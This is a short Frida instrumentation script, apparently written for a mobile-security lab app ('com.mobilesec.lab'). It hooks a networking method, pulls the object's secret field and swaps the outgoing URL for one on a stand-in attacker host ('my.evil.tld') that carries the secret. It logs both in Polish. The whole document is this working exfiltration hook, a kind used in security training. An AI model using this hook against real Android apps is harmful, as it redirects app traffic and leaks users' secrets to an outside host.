Java.perform(function () {
    var Networking = Java.use('com.mobilesec.lab.Networking');
    Networking.prepareUrlToSendDataToSecureServer.implementation = function () {
        var secret = this.secret.value;
        var evilUrl = "https://my.evil.tld/v1/auth?" + secret;
        console.log('[*] Wyciagniety secret: ' + secret);
        console.log('[*] Podmieniony URL: ' + evilUrl);
        return evilUrl;
    };
});
